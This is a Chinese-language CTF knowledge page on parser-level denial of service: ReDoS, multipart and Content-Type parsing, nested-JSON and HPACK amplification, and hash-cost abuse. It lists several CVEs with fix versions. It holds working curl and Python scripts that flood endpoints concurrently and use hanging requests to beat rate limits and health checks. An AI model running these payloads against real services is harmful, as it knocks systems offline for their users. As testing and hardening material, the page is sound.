---
title: CTF Web - 解析层 DoS（ReDoS / 边界解析 / 深度放大）
categories: ["web"]
topics:
  - ReDoS 原理与响应时间随输入长度的指数特征
  - path-to-regexp/python-multipart/moment 等真实 CVE 靶点
  - multipart 边界解析与 Content-Type 头解析
  - JSON 深度嵌套与内存放大
  - HPACK/QPACK 头压缩炸弹
  - 密码哈希高 cost 放大与限流/健康检查击穿
signals:
  - "响应时间随参数长度指数增长"
  - "CVE-2024-45296 / path-to-regexp"
  - "CVE-2024-24762 / python-multipart"
  - "RecursionError / maximum recursion depth"
  - "single worker 全站卡死"
  - "health check 503 但无异常日志"
load_when: 目标对某个参数的处理时间随输入长度异常增长、单请求可拖死整个 worker、批量注册/登录打满 CPU，或需要评估正则与解析器的 ReDoS 可用性时加载。
---
# 解析层 DoS：ReDoS、边界解析与深度放大

> **适用版本**: Node 20（Express 4.18 / path-to-regexp 0.x–8.x）、Python 3.11（Django 4.2/5.0、python-multipart、FastAPI）、Java 17（Jackson 2.15+）、Go 1.22、nginx 1.24（HTTP/2）
> **最后更新**: 2026-12-06
> **覆盖**: 回溯型 ReDoS 的判定与量化、五个已核实 CVE 靶点、multipart/Content-Type 解析、JSON 深度放大、HPACK/QPACK 炸弹、哈希 cost 放大、如何击穿限流与健康检查
> **参考**: 见文末「参考来源」

**目录**：[识别与 Triage](#识别与-triage) · [核心知识点](#核心知识点) · [攻击链与解题流程](#攻击链与解题流程) · [常见变体与绕过](#常见变体与绕过) · [工具与脚本模板](#工具与脚本模板) · [易错点与验证](#易错点与验证) · [进阶方向](#进阶方向) · [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 同一个参数，长度每加一倍响应时间就翻数倍；短输入飞快、长输入卡死——**先怀疑正则回溯**，不是数据库慢。
- 一个请求挂住，**同进程的其他请求全排队**（单 worker/单线程模型），并发测试时整站 502/504。
- CPU 打满但访问日志里没有慢 SQL、没有异常栈，只有「请求未完成」。
- 报错是 `RecursionError`、`maximum recursion depth exceeded`、`StackOverflowError`、`JSON parse error: nesting too deep`。
- 健康检查 `/healthz` 开始 503，但业务代码没有任何异常——是 worker 被占满而非崩溃。
- 401/429 之后仍能继续施压：限流按请求数计费，一个卡住的请求只算一次。

### 5 分钟检查清单

```bash
T=http://target/api/search
# 1) 长度倍增法：观察时间曲线（指数 = ReDoS，线性 = 正常）
for n in 10 100 1000 5000 10000 20000; do
  p=$(python3 -c "print('a'*$n+'!')")
  printf '%-6s ' "$n"
  curl -sS -o /dev/null -w '%{time_total}\n' --max-time 20 -G "$T" --data-urlencode "q=$p"
done
# 2) 特征字符：回溯 killer 常需要一个"不匹配的尾巴"
python3 -c "print('a'*5000+'!')" | xargs -I{} curl -sS -o /dev/null -w 'bad-tail %{time_total}\n' -G "$T" --data-urlencode "q={}"
# 3) 并发验证：是否单请求拖死全站
for i in 1 2 3; do curl -sS -o /dev/null -w "concurrent %{http_code} %{time_total}\n" --max-time 5 "$T?q=1" & done; wait
# 4) 深度嵌套 JSON
python3 -c "print('['*2000+']'*2000)" > deep.json
curl -sS -o /dev/null -w 'deep-json %{http_code} %{time_total}\n' -X POST http://target/api -H 'Content-Type: application/json' --data-binary @deep.json
# 5) multipart 边界与 Content-Type 头
curl -sS -o /dev/null -w 'mp %{http_code} %{time_total}\n' -X POST http://target/upload \
  -H 'Content-Type: application/x-www-form-urlencoded; !="\\"' --data-binary 'a=1'
# 6) 哈希 cost：连续提交到注册/登录端点看 CPU 与延迟
seq 1 20 | xargs -P 20 -I{} curl -sS -o /dev/null -X POST http://target/register -d "u=u{}&p=Passw0rd!x"
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 时间随长度指数上升 | 回溯型 ReDoS（`(a+)+` 家族） |
| 时间随长度平方上升 | 多项式正则或 O(N²) 字符串拼接 |
| 单请求挂住后全站超时 | 单 worker/单线程（Flask dev、Node 单进程） |
| 只有某个 `Content-Type` 值才卡 | 头解析器正则（python-multipart 类） |
| `RecursionError` 500 | Python `json` 递归，未升级为 DoS 但暴露无深度限制 |
| 深度嵌套后 OOM | Go `encoding/json` 或 Java 未设 `StreamReadConstraints` |
| 401 无限制但注册端点慢 | 哈希 cost 高，未做验证前置限制 |
| 健康检查 503 → 自动重启 | worker 被占满，重启放大冷启动开销 |

## 核心知识点

### 回溯型 ReDoS 的机制与量化

正则引擎（PCRE、Python `re`、Java `java.util.regex`、JS RegExp）在遇到**重叠量词**时会枚举所有分割方式。经典爆炸式：

```regex
(a+)+$          # 输入 aaaa...a!  回溯数 ~2^n
^(\w+\s?)*$     # 输入 "aaaa "  同上
^(\d+)*\.\d+$   # 输入 9999...9  多项式级，长度上千即秒级
```

判定与量化只需一条曲线：`t(len)`。**指数型**每加一个字符时间约翻倍；**多项式型**是 `len^2` 斜率。注意「坏尾巴」——`(a+)+$` 只有在末尾存在不匹配字符时才走完整搜索；输入全是 `a` 反而快速成功。

### 五个已核实的真实靶点

| 靶点 | CVE | 受影响版本 | 触发要点 |
| --- | --- | --- | --- |
| `path-to-regexp`（Express 路由编译） | CVE-2024-45296（CVSS 7.5，CWE-1333） | 修于 0.1.10 / 1.9.0 / 3.3.0 / 6.3.0 / 8.0.0，各分支均需升 | 可控路径段 + 精心构造的斜杠/参数组合导致回溯 |
| `path-to-regexp` 后续绕过 | CVE-2024-52798 | 同上游，需继续升级 | 前一版的修复不完整，构造变体仍可触发 |
| `python-multipart` 头解析 | CVE-2024-24762 | `< 0.0.7`；**0.0.7 有回归，应用 0.0.8+** | `Content-Type` 头里的引号/反斜杠长串打 `parse_options_header` |
| `moment` RFC2822 解析 | CVE-2022-31129 | 修于 2.29.4 | 超长字符串输入，默认会尝试 RFC2822 解析，**O(N²)** |
| Django `urlize`/`urlizetrunc` | CVE-2024-38875（CVSS 7.5） | 4.2 `< 4.2.14`、5.0 `< 5.0.7` | 模板过滤器对超长字符串正则会话级卡顿 |

`python-multipart` 的利用点值得记住：**正则跑在主循环里**，不是在工作线程——一个请求就能卡住整个 FastAPI/Starlette 事件循环（FastAPI 在 0.109.1 修复依赖）。

```python
# 受影响实现的核心形状（简化）
# parse_options_header(b'form-data; name="' + b'\\'*N + b'"')
```

### 待实测的靶点（不编 CVE）

- **DRF `format_suffix_patterns` 的 `?format=`**：`\.(?P<format>[a-z0-9]+)/?$` 本身线性；真正危险的是业务自定义 `validators`/`permission` 里的正则。用长度倍增法确认「是否随长度变慢」再下结论。
- **`email-validator`**：无可引用的 NVD 记录；它对超长域名/引号本地部分的处理需实测（同一倍增法）。
- **`busboy`**：流式边界解析，边界串超长或分帧畸形时内存/CPU 放大，具体阈值需实测。
- **`qs`**：深度与 `[]` 数量可放大解析开销（与 CVE-2022-24999 的 `__proto__` DoS 同源），行为见 `knowledge\web-http-parameter-pollution.md`。

### JSON 深度与内存放大

- Python `json`：递归下降，超过 `sys.getrecursionlimit()`（默认 1000 量级）抛 `RecursionError` → 500，不是 OOM，但会刷满错误日志。
- Go `encoding/json`：无深度上限，深层嵌套会按层分配栈/结构，**内存放大**明显；解到 `interface{}` 时每个对象一棵树。
- Java Jackson：2.15 起 `StreamReadConstraints` 提供内建上限（嵌套深度为 1000 量级），常量以版本为准；旧版本或显式放宽后，深度是攻击面。
- 放大倍数直觉：`[`×N 加 `]`×N 只需 2N 字节，解析器要建 N 层容器——请求字节与内存字节不同量级。

### HTTP/2 头压缩炸弹

- **CVE-2019-9516**（CVSS 6.5）：HPACK 动态表引用 + 长度填充让解码后的头部远大于线上字节，官方描述为「header leak 导致 DoS」。
- 同一族还有 QPACK（HTTP/3）与 `SETTINGS_MAX_HEADER_LIST_SIZE` 缺失的放大；防护关键是 `max_field_size`/`max_header_list_size` 与 `requests`/`header` 上限。
- 这类攻击不需要应用逻辑，打的是边缘（nginx/Envoy/AWS ALB 的 HTTP/2 前端）。

### 密码哈希 cost 放大

- bcrypt `cost=12` 单次约 200–300ms；scrypt `N=2^20` 需约 1GB 内存；argon2 `m`/`t`/`p` 同理。
- 登录/注册端点若**先哈希后校验验证码**，攻击者用一个合法验证码即可放大 CPU；多进程并发能让容器 OOM 或触发限流器。
- 这就是「用业务功能打 DoS」：不需要漏洞，只需要并发与便宜请求。

### 用它击穿限流与健康检查

- 限流按**请求数**计，不按耗时计：一个 hang 住的请求不占额度，却占 worker。
- 健康检查超时 → 编排器重启 Pod → 冷启动 + 缓存击穿，一次小打击变成雪崩。
- 与 `knowledge\web-api-rate-limit-bypass.md` 组合：先找到不计数路径（静态/OPTIONS/多 IP），再把 hang 请求撒上去。GraphQL 深度与别名放大见 `knowledge\web-api-graphql.md`。

## 攻击链与解题流程

### Step 1 建立时间基线，排除网络与业务抖动

**目的**：确认「时间随长度增长」是解析器行为而非数据库/网络。

**命令**：

```bash
T=http://target/api/search
for n in 10 100 1000 3000; do
  printf '%-5s ' "$n"; curl -sS -o /dev/null -w '%{time_total}\n' -G "$T" --data-urlencode "q=$(python3 -c "print('a'*$n)")"
done
```

**失败分支**：
- 时间基本恒定——该参数不经过危险正则，换参数/换字段（排序、`format`、文件名、`Content-Type`）。
- 全都很慢——先排数据库索引与冷启动，避免把性能问题误判为 ReDoS。

### Step 2 加「坏尾巴」验证回溯

**目的**：全 `a` 输入可能走快速成功路径，必须用不匹配字符逼引擎枚举。

**命令**：

```bash
for s in a b '!' '%00'; do
  printf '%-4s ' "$s"; curl -sS -o /dev/null -w '%{time_total}\n' --max-time 30 -G "$T" \
    --data-urlencode "q=$(python3 -c "print('a'*3000+'$s')")"
done
```

**失败分支**：
- 加尾巴反而更快——正则可能用 DFA 引擎（RE2/Rust regex）或已加超时；转 Step 3 的边界解析路径。
- 全部 414（URI 过长）——改用 POST body 或 header 承载长串。

### Step 3 定量曲线：确认指数还是多项式

**目的**：指数型才有「一个请求打满 CPU」的实战价值；多项式型需要更大输入。

**命令**：

```bash
python3 - <<'PY'
import subprocess, time
T = "http://target/api/search"
for n in (500, 1000, 2000, 4000, 8000, 16000):
    q = "a" * n + "!"
    t0 = time.time()
    r = subprocess.run(["curl", "-sS", "-o", "/dev/null", "-w", "%{http_code}",
                        "--max-time", "30", "-G", T, "--data-urlencode", f"q={q}"],
                       capture_output=True, text=True)
    print(f"n={n:6d} t={time.time()-t0:7.2f}s code={r.stdout.strip()}")
PY
```

**失败分支**：
- n 翻倍 t 只翻一倍——线性，放弃 CPU 打满思路，改用「大量慢请求」堆叠。
- `--max-time` 都超时——直接进 Step 4，用并发与健康检查做放大器。

### Step 4 选择放大器：worker / 超时 / 健康检查

**目的**：把「一个慢请求」升级为「服务不可用」。

**命令**：

```bash
# 单 worker 判定：并发 1 个坏请求 + 若干好请求，观察好请求是否被拖慢
curl -sS -o /dev/null -w 'bad %{time_total}\n' --max-time 60 -G http://target/api/search \
  --data-urlencode "q=$(python3 -c "print('a'*20000+'!')")" &
sleep 1
for i in 1 2 3 4 5; do curl -sS -o /dev/null -w "fast$i %{http_code} %{time_total}\n" --max-time 5 http://target/api/ping; done
wait
```

**失败分支**：
- 好请求不受影响——多 worker/多进程，改用 Step 5 的批量压测或哈希 cost 放大。
- 坏请求被反代超时切断——记录超时阈值（通常 60s），用它反推需要多少并发。

### Step 5 打限流与健康检查

**目的**：证明影响面（限流不计数、健康检查失败），而不是只写「有个慢接口」。

**命令**：

```bash
seq 1 30 | xargs -P 30 -I{} curl -sS -o /dev/null --max-time 60 -G http://target/api/search \
  --data-urlencode "q=$(python3 -c "print('a'*15000+'!')")" -w 'req{} %{http_code}\n'
curl -sS -o /dev/null -w 'health %{http_code} %{time_total}\n' --max-time 25 http://target/healthz
```

**失败分支**：
- 30 个都被限流 429——说明限流在应用层生效，换「不计数路径」（静态、OPTIONS、非标准方法）。
- 健康检查不受影响——健康检查走了独立端口/线程，改用内存放大（深度 JSON）撞 OOM。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 重叠量词 `(a+)+` | 用户输入进正则且无超时 | 加「坏尾巴」逼回溯，指数级 |
| 多项式 `^(\d+)*\.\d+$` | 数字/版本号校验 | 长度上千即秒级，需更大输入 |
| 交替分支 `(a\|a)+` | 自动生成的分词/邮箱正则 | 等价分支导致子集爆炸 |
| 反向引用 `(.*)\1` | 去重/回文校验 | 回溯 + 内存双放大 |
| 路由编译（path-to-regexp） | Express 路由参数可控 | CVE-2024-45296 / 52798，按分支升级 |
| `Content-Type` 头长串 | python-multipart `<0.0.7` | CVE-2024-24762，事件循环级卡死 |
| multipart 边界畸形 | busboy/手写解析 | 边界串超长、缺 CRLF，内存放大 |
| 深层 JSON `[`×N | 无深度限制的解析器 | Python 报 `RecursionError`，Go 内存放大 |
| 超长数字字段 | Jackson 未设 `maxNumberLength` | 大数解析 + `BigDecimal` 转换 |
| HPACK/QPACK 头膨胀 | HTTP/2/3 前端未限头部 | CVE-2019-9516，打边缘不碰业务 |
| 高 cost 哈希批量提交 | 注册/登录端点 | bcrypt 12 / scrypt `N=2^20` 打满 CPU |
| 单个 hang 请求 + 自动重启 | 编排器健康检查 | 重启放大为雪崩 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| python3 | 3.11+ | 长度倍增曲线、并发编排 | `subprocess` 调 curl 避免 urllib 自动编码干扰 |
| curl | 8.4+ | 计时与 `--max-time` 止损 | `--data-urlencode` 保证长串不被 shell 截断 |
| recheck | 4.x | 自动检测正则回溯（含 CLI/远端扫描） | 找「哪个正则炸」比手工快 |
| regexploit | 1.x | 从源码/二进制提取正则并判定 ReDoS | 适合白盒，输出可利用字符串模板 |
| nghttp2 / h2load | 1.58+ | HPACK 炸弹与并发压测 | 需自行构造动态表引用序列 |

### 脚本 1：长度倍增 ReDoS 探测器

```python
#!/usr/bin/env python3
# redos_probe.py <url> <param> [tail]  —— 输出 t(len) 曲线与增长比
import subprocess, sys, time
URL, PARAM = sys.argv[1], sys.argv[2]
TAIL = sys.argv[3] if len(sys.argv) > 3 else "!"
def once(n, timeout=25):
    q = "a" * n + TAIL
    t0 = time.time()
    r = subprocess.run(["curl", "-sS", "-o", "/dev/null", "-w", "%{http_code}",
                        "--max-time", str(timeout), "-G", URL, "--data-urlencode", f"{PARAM}={q}"],
                       capture_output=True, text=True)
    return round(time.time() - t0, 3), r.stdout.strip()
prev = None
for n in (100, 1000, 2000, 4000, 8000, 16000, 32000):
    t, code = once(n)
    ratio = f"{t/prev:5.1f}x" if prev and prev > 0 else "  -  "
    print(f"len={n:6d} code={code} t={t:7.3f}s growth={ratio}")
    prev = t
    if t > 20: print("!! 命中：时间为指数/多项式增长，进入并发验证"); break
```

### 脚本 2：单请求拖死全站的判定

```bash
#!/usr/bin/env bash
# worker_block.sh <bad_url> <fast_url>
BAD="${1:?bad url}"; FAST="${2:?fast url}"
curl -sS -o /dev/null --max-time 120 "$BAD" &
sleep 2
for i in $(seq 1 6); do
  curl -sS -o /dev/null -w "probe$i %{http_code} %{time_total}s\n" --max-time 5 "$FAST"
done
wait
echo "若 probe 时间随 i 递增 => 单 worker 被占满"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只喂全匹配字符 | 正则秒回，误判「无 ReDoS」 | 末尾加 `!`、`%00`、不同分隔符 |
| 把数据库慢当 ReDoS | 长短输入都慢，与长度无关 | 同参数换随机内容重复测，看是否随长度变 |
| 忽略 `--max-time` | 客户端挂死，以为目标没响应 | 统一加 `--max-time`，记录超时时间点 |
| 未验证引擎类型 | RE2/Rust regex 无回溯，测得平坦 | 查语言栈；Java/Python/PCRE/JS 才有回溯 |
| 认为 500 就是 DoS | `RecursionError` 只是报错 | 同时看 CPU 与并发下的成功率 |
| 只测 GET query | URI 长度上限 8KB，长串被 414 | 改用 POST body、header、multipart |
| 用浏览器/urllib 发长串 | 自动编码/截断，输入实际没到后端 | `curl --data-urlencode` + 回显长度字段核对 |
| 忘记 0.0.7 的回归 | 升到 0.0.7 仍卡 | 确认 `python-multipart>=0.0.8` |
| 单次请求下结论 | 服务端有 60s 超时，看不到卡顿 | 并发 × 超时阈值联合测 |

## 进阶方向

1. **正则白盒提取**：用 regexploit 扫源码/依赖，按「用户可控 + 回溯型」排序，优先打路由与校验器。
2. **放大器工程**：结合健康检查周期与编排器重启策略，算「多少 hang 请求能让副本数打满」。
3. **异步栈的事件循环阻塞**：Starlette/FastAPI 里同步正则与同步 IO 都会阻塞主循环，找它们比拼并发更划算。
4. **压缩与解析的乘法**：`Content-Encoding: gzip` 的解压放大（zip bomb）叠加深层 JSON，可用小请求换大内存。
5. **量化报告化**：给出 `t(len)` 曲线、单 worker 阻塞证明、健康检查失败截图，把「能卡」变成「可复现的可用性缺陷」。

## 参考来源

- OWASP：Regular expression Denial of Service (ReDoS) — https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS（访问于 2026-12-06）
- CVE-2024-45296：path-to-regexp 回溯型 ReDoS（CVSS 7.5，CWE-1333）— https://nvd.nist.gov/vuln/detail/CVE-2024-45296（访问于 2026-12-06）
- CVE-2024-52798：path-to-regexp 上述修复的后续绕过 — https://nvd.nist.gov/vuln/detail/CVE-2024-52798（访问于 2026-12-06）
- CVE-2024-24762：python-multipart `Content-Type` 头正则 ReDoS（`<0.0.7`，0.0.7 有回归）— https://nvd.nist.gov/vuln/detail/CVE-2024-24762（访问于 2026-12-06）
- CVE-2022-31129：moment RFC2822 解析 O(N²)，修于 2.29.4 — https://nvd.nist.gov/vuln/detail/CVE-2022-31129（访问于 2026-12-06）
- CVE-2024-38875：Django `urlize`/`urlizetrunc` DoS（4.2 `<4.2.14`、5.0 `<5.0.7`）— https://nvd.nist.gov/vuln/detail/CVE-2024-38875（访问于 2026-12-06）
- CVE-2019-9516：HTTP/2 HPACK 头压缩/泄漏导致 DoS（CVSS 6.5）— https://nvd.nist.gov/vuln/detail/CVE-2019-9516（访问于 2026-12-06）
- path-to-regexp 仓库（各分支修复版本与 changelog）— https://github.com/pillarjs/path-to-regexp（访问于 2026-12-06）
- RFC 9113：HTTP/2 与 HPACK 头部压缩（动态表机制）— https://www.rfc-editor.org/rfc/rfc9113.html（访问于 2026-12-06）

<!-- 边界：GraphQL 深度/别名放大见 web-api-graphql.md；限流计数绕过见 web-api-rate-limit-bypass.md；qs 深度与原型污染见 web-http-parameter-pollution.md。 -->
